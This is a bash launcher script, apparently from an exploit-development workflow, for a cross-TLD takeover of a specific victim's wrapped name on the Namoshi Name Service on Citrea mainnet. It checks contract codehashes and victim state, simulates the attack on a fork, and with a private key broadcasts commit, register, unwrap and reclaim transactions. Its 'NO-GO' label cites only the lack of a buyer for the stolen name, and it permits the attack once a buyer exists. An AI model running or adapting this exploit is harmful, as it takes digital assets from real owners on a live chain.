#!/usr/bin/env bash
# EX-408 Namoshi Name Service cross-TLD shared ERC-721 takeover — guarded launcher.
# VERDICT: NO-GO. Exploit is live and fresh-fork verified, but Namoshi names have no
# observable exit/bid; registration costs $12-$50 in cBTC and realizable value is $0.
#
# Default --dry-run: read-only preflight + local fork simulation. No key, no broadcast.
# --broadcast is double-gated, requires PRIVATE_KEY and SECRET_HASH from env, and must
# NOT be used without an independent verified buyer (NO-GO).
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

RPC_URL="${RPC_URL:?set RPC_URL to a Citrea mainnet read RPC (chain id 4114)}"
PINNED_BLOCK="${PINNED_BLOCK:-17252598}"
FORK_BLOCK="${FORK_BLOCK:-$PINNED_BLOCK}"
LABEL="${LABEL:-unique}"

REGISTRY="0x9fA2e2370dF8014EE485172bF79d10D6756034A8"
BASEREG="0xDB814a8C706e040F6615F37509ae3a38721577e8"
CONTROLLER="0xa08728ca65b6b980059dB463AD2714dfffa848cf"
NW="0xd141a197c8A68D9175C201229ae3bf5a7972e8b1"
RESOLVER="0x716342C3231A50B55522F16f55ed76B5Bf29df76"
ORACLE="0x6eb37645602835CEAd80a34d17B00029369d7C0d"
USDORACLE="0xc555c100db24df36d406243642c169cc5a937f09"
VICTIM="0x0994feA13A3d771b9Af0ce5D465EdfC5AAee8ee5"

EXPECTED_REG_HASH="0x061689d738b30813f1219bc79c58f85c768e7590ec8ca1dcc76e7fbb9f157c5d"
EXPECTED_BASEREG_HASH="0x05d099e8e46fe787210b76b59a8ff08741e2e0fb4ba5654d9bea4d8a9ceabd70"
EXPECTED_CTRL_HASH="0x34bf9a7e183df2ecd838dd1907af36bb4fd086481a6f27561652ed61d286a354"
EXPECTED_NW_HASH="0xe034baeb84199e0fb7ecc7a97d140745ec2800aacfef111c82ea46d1be705688"
EXPECTED_RES_HASH="0x71a215796e1bf600272f9f0bf50bfeb181be24dce9e006dfa85fe5973079a69f"
EXPECTED_ORACLE_HASH="0xd523a0ddffec6748b26d3490406edac79bd090b23747716bd3a1e6750b89b7a0"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "4114" ]]; then
  echo "ABORT: chain id=$chain_id expected 4114 (Citrea)" >&2
  exit 1
fi

for pair in \
  "$REGISTRY:$EXPECTED_REG_HASH:registry" \
  "$BASEREG:$EXPECTED_BASEREG_HASH:baseregistrar" \
  "$CONTROLLER:$EXPECTED_CTRL_HASH:controller" \
  "$NW:$EXPECTED_NW_HASH:namewrapper" \
  "$RESOLVER:$EXPECTED_RES_HASH:resolver" \
  "$ORACLE:$EXPECTED_ORACLE_HASH:price_oracle"; do
  IFS=: read -r addr expected name <<<"$pair"
  actual=$(cast keccak "$(cast code "$addr" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")")
  if [[ "$actual" != "$expected" ]]; then
    echo "ABORT: $name codehash mismatch $actual expected $expected at block $FORK_BLOCK" >&2
    exit 1
  fi
done

LABELHASH=$(cast keccak "$LABEL")
NODE_CITREA=$(python3 - "$LABEL" <<'PY'
import sys, subprocess
def k(b):
    return subprocess.check_output(["cast","keccak","0x"+b.hex()], text=True).strip()[2:]
root="45e2eb5062b833c50fa834c0e45b3051fe61426b0a0a4d9e6b19239b600a033d"
lh=k(sys.argv[1].encode())
print("0x"+k(bytes.fromhex(root)+bytes.fromhex(lh)))
PY
)
NODE_BTC=$(python3 - "$LABEL" <<'PY'
import sys, subprocess
def k(b):
    return subprocess.check_output(["cast","keccak","0x"+b.hex()], text=True).strip()[2:]
root="f702f1b03281458158bc938ae02bb9e415467e8a03af28a2c5e55b6a55192b77"
lh=k(sys.argv[1].encode())
print("0x"+k(bytes.fromhex(root)+bytes.fromhex(lh)))
PY
)

reg_owner_citrea=$(cast call "$REGISTRY" "owner(bytes32)(address)" "$NODE_CITREA" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
reg_resolver_citrea=$(cast call "$REGISTRY" "resolver(bytes32)(address)" "$NODE_CITREA" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
reg_owner_btc=$(cast call "$REGISTRY" "owner(bytes32)(address)" "$NODE_BTC" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
base_owner=$(cast call "$BASEREG" "ownerOf(uint256)(address)" "$(cast to-dec "$LABELHASH")" --block "$FORK_BLOCK" --rpc-url "$RPC_URL")
exp_false=$(cast call "$BASEREG" "nameExpires(uint256,bool)(uint256)" "$(cast to-dec "$LABELHASH")" false --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
exp_true=$(cast call "$BASEREG" "nameExpires(uint256,bool)(uint256)" "$(cast to-dec "$LABELHASH")" true --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
avail_false=$(cast call "$BASEREG" "available(uint256,bool)(bool)" "$(cast to-dec "$LABELHASH")" false --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
avail_true=$(cast call "$BASEREG" "available(uint256,bool)(bool)" "$(cast to-dec "$LABELHASH")" true --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
nw_bal=$(cast call "$NW" "balanceOf(address,uint256)(uint256)" "$VICTIM" "$(cast to-dec "$NODE_CITREA")" --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
price=$(cast call "$CONTROLLER" "rentPrice(string,uint256,bool)(uint256,uint256)" "$LABEL" 31536000 true --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | head -1 | awk '{print $1}')
min_age=$(cast call "$CONTROLLER" "minCommitmentAge()(uint256)" --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
btc_usd_raw=$(cast call "$USDORACLE" "latestAnswer()(int256)" --block "$FORK_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')
gas_price=$(cast gas-price --rpc-url "$RPC_URL")
head=$(cast block-number --rpc-url "$RPC_URL")

python3 - "$price" "$btc_usd_raw" <<'PY'
import sys
price=int(sys.argv[1]); usd=int(sys.argv[2])/1e8
fee=price/1e18
print(f"  rentPrice(unique,365d,btc)={price} wei = {fee:.15f} cBTC = ${fee*usd:.2f} at oracle BTC/USD ${usd:.2f}")
PY

echo "EX-408 preflight (NO-GO unless an independent name buyer exists)"
echo "  chain_id=$chain_id latest_block=$head fork_block=$FORK_BLOCK pinned_reference=$PINNED_BLOCK gas_price_wei=$gas_price"
echo "  label=$LABEL labelhash=$LABELHASH node_citrea=$NODE_CITREA node_btc=$NODE_BTC"
echo "  registry.owner(citrea)=$reg_owner_citrea resolver=$reg_resolver_citrea owner(btc)=$reg_owner_btc"
echo "  basereg.ownerOf=$base_owner nameExpires(citrea)=$exp_false nameExpires(btc)=$exp_true available(citrea)=$avail_false available(btc)=$avail_true"
echo "  nameWrapper.balanceOf(victim,node_citrea)=$nw_bal minCommitmentAge=${min_age}s"
echo '  ECONOMICS: protocol fee $12.00 (6-char) + gas ~$0.08 + funding ~$1.00 = ~$13.08 all-in; realizable exit = $0 (no Namoshi DEX/marketplace bid).'

if [[ "$reg_owner_citrea" != "$NW" || "$reg_resolver_citrea" != "$RESOLVER" || "$base_owner" != "$NW" ]]; then
  echo "ABORT: victim state changed or already taken over" >&2
  exit 1
fi
if [[ "$avail_false" != "false" || "$avail_true" != "true" || "$reg_owner_btc" != "0x0000000000000000000000000000000000000000" || "$nw_bal" != "1" ]]; then
  echo "ABORT: expected unique.citrea wrapped on citrea and free on btc; state mismatch" >&2
  exit 1
fi
if [[ "$exp_false" == "0" ]]; then
  echo "ABORT: victim citrea expiry is zero" >&2
  exit 1
fi

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no key, no broadcast). Simulating full commit -> warp20 -> register -> unwrap -> reclaim on fork..."
  FOUNDRY_OUT="${TMPDIR:-/tmp}/ex408_forge_out" FOUNDRY_CACHE_PATH="${TMPDIR:-/tmp}/ex408_forge_cache" \
    PHASE=dryrun CONFIRM_BROADCAST=NO ATTACKER="${ATTACKER:-0x000000000000000000000000000000000000dEaD}" \
    forge script src/NamoshiCrossTld.s.sol:NamoshiCrossTld --fork-url "$RPC_URL" --fork-block-number "$FORK_BLOCK" -vvvv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY in env for --broadcast}"
: "${SECRET_HASH:?set SECRET_HASH to a fresh random 32-byte secret (decimal uint) for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND_EX408" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX408" >&2
  exit 1
fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_EX408_NO_MARKET" ]]; then
  echo "ABORT: NO-GO package. Set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_EX408_NO_MARKET only with an independent verified buyer paying > cost+$5." >&2
  exit 1
fi

ATTACKER_ADDR=$(cast wallet address --private-key "$PRIVATE_KEY")
echo "  broadcast phase 1/2: commit from $ATTACKER_ADDR"
FOUNDRY_OUT="${TMPDIR:-/tmp}/ex408_forge_out" FOUNDRY_CACHE_PATH="${TMPDIR:-/tmp}/ex408_forge_cache" \
  PHASE=commit CONFIRM_BROADCAST="$CONFIRM_BROADCAST" \
  forge script src/NamoshiCrossTld.s.sol:NamoshiCrossTld --rpc-url "$RPC_URL" --broadcast -vvvv
echo "  waiting 15s for minCommitmentAge=${min_age}s ..."
sleep 15
echo "  broadcast phase 2/2: register -> unwrap -> reclaim"
FOUNDRY_OUT="${TMPDIR:-/tmp}/ex408_forge_out" FOUNDRY_CACHE_PATH="${TMPDIR:-/tmp}/ex408_forge_cache" \
  PHASE=execute CONFIRM_BROADCAST="$CONFIRM_BROADCAST" \
  forge script src/NamoshiCrossTld.s.sol:NamoshiCrossTld --rpc-url "$RPC_URL" --broadcast -vvvv
echo "BROADCAST complete. Verify registry.owner($NODE_CITREA)==$ATTACKER_ADDR; remember NO observable exit, do not expect cash."
